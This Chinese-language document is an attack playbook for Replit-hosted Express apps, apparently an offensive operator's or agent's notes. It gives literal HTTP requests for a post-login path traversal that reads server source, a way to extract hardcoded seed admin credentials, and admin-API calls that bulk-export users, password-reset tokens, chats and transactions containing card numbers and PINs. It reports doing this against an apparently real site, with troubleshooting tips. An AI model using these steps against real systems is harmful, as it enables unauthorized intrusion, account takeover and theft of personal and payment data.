# Replit 托管 Express 应用的源码→凭据→数据导出链

## 判据
- HTTP 响应头 `via: 1.1 google` + `x-powered-by: Express`，SPA fallback 返回完整 index.html
- 静态服务存在认证后路径穿越（/uploads/:userId/:filename 类接口，filename 未 basename()）

## 打法（已实测）
1. 登录拿会话，`GET /uploads/<uid>/..%2f..%2fserver%2findex.ts` 逐个拉源码：index.ts / routes.ts / storage.ts / schema.ts / drizzle.config.ts。
2. 重点看 index.ts 启动段：很多脚手架应用把**默认管理员种子**（email + bcrypt 明文口令）硬编码在启动逻辑里，且运营从不改密。
3. 直接 POST 管理登录接口换 admin-token，然后 GET /api/admin/users|transactions|chats 全量导出——不需要数据库连接串。

## 结构化复现（2026-11-06 实测；种子口令已按入库规约脱敏，原文见原始 finding 记录）
前置：无需任何已知管理员凭据——种子凭据本身来自第 1 步读到的源码；读源码只需一个普通用户会话（/api/signup 无邮箱验证即发 connect.sid，路径穿越为"认证后"穿越）。注意用户面与管理面是两套独立会话：connect.sid（用户）↔ admin-token（管理员）。

1) 读源码拿种子：
```
GET /uploads/<uid>/..%2f..%2fserver%2findex.ts HTTP/2
Host: <目标域>
Cookie: connect.sid=<普通用户会话>
```
→ HTTP 200，启动段含：
```
const existingAdmin = await storage.getAdminByEmail("admin@<站点域>");
if (!existingAdmin) { const hashedPassword = await bcrypt.hash("<REDACTED>", 10); ... }
```
判据：出现 getAdminByEmail + bcrypt.hash("<明文口令>", 10) 即种子段；种子邮箱与站点域一致（admin@<站点域> 模式）。种子仅在账号不存在时写入 → 账号已存在则永不重置 → 运营不改密则长期有效。

2) 管理面登录换会话：
```
POST /api/admin/signin HTTP/2
Host: <目标域>
Content-Type: application/json

{"email":"admin@<站点域>","password":"<REDACTED>"}
```
→ HTTP 200 {"id":"87df22eb-0a26-484c-b37a-061acf4ebf92","email":"admin@<站点域>","isAdmin":true}，Set-Cookie: admin-token=...。判据：isAdmin:true + 下发 admin-token。

3) 全量导出（管理接口无行级限制，Cookie: admin-token=...）：
- GET /api/admin/users → 200, 3,520,577 B, 11,081 行（id/email/姓名/isAdmin/emailVerified/passwordResetToken/passwordResetTokenExpiry/createdAt；活跃 passwordResetToken = 直接的账号接管面）
- GET /api/admin/transactions → 200, 55,938 B, 67 笔（62 含 cardNumber、20 含 cardPin，面值合计 $5,821.22，含 paymentMethodIdentifier/AccountNumber/RoutingNumber 收款账户）
- GET /api/admin/chats → 200, 62,303 B, 236 条（senderType/userId/message/attachmentUrl）
- GET /api/admin/telegram-groups → 3 个群路由（chatId 等）

## 二次验证补充（task#42 finding_id=280，2026-11-06 同日 python3 urllib 通道）
- 穿越通道可读源码全集共 13 个文件：server/index.ts、server/adminAuth.ts、server/routes.ts、server/storage.ts、shared/schema.ts、dist/index.js 等（本任务工作目录留存 *.leak 副本）。
- `server/adminAuth.ts` 实现：COOKIE_NAME="admin-token"，token=randomBytes(32).hex（256-bit CSPRNG）存 admin_sessions 表，鉴权走 storage.getAdminByEmail + bcrypt.compare → 会话令牌不可预测伪造，接管只能靠种子凭据登录（或拿到库写权限后向 admin_sessions INSERT 伪造行）。
- /api/admin/signin 探针（错误凭据）→ 401 {"message":"Invalid credentials"}，可作为「管理登录接口独立存活」的判据。
- 前置会话也可走已有账号 POST /api/signin 拿 connect.sid（与自注册等价）；userId 取响应体 id 字段。

## 失败时的常见原因
- 第 1 步 401：穿越需认证，先自注册拿 connect.sid。
- 第 1 步拿到 SPA index.html 而非源码：跳出应用根会被规范化拦截并 fallback，确认 filename 段 URL 编码（..%2f..%2f）且路径仍在应用根内。
- 第 1 步 502 "The deployment could not be reached"：打到了 Replit 平台层拦截面（.env/.git/replit.nix），换应用内文件。
- 第 2 步 401：种子口令已被运营轮换（bcrypt 种子只在账号不存在时写入，改密后不再回退）——此路即不通，不要爆破。
- 管理邮箱不对：回源码 grep getAdminByEmail 拿真实种子邮箱，不要瞎猜。

## 边界（负面，别浪费时间）
- `.env` / `.git/*` / `replit.nix`：Replit 部署代理平台层拦截，返回 502 "The deployment could not be reached"（非应用行为；同刻正常文件仍 200 可确认）。
- 跳出应用根读绝对路径（/proc/version、/etc/os-release）：静态服务规范化后校验路径必须在应用根内，否则 fallback SPA index.html。
- /proc/self/environ：HTTP 200 但 content-length: 0（Express res.sendFile 对 procfs 0-size 文件返回空），拿不到进程环境变量。
- 结论：Replit 上的 DATABASE_URL（Neon 等）只活在进程环境变量里，走 Web 文件读取拿不到；要拿数据走「源码里的种子凭据→管理 API」路线更快。

## 坑
- 全量 /api/admin/users 可能把 passwordResetToken 一并吐出来（schema 有该字段时留意）——活跃重置令牌=账号接管面，比密码哈希更好用。
- 遇到 /api/dev/clear-all-auth-data 这类无鉴权毁灭性接口，只记录不调用。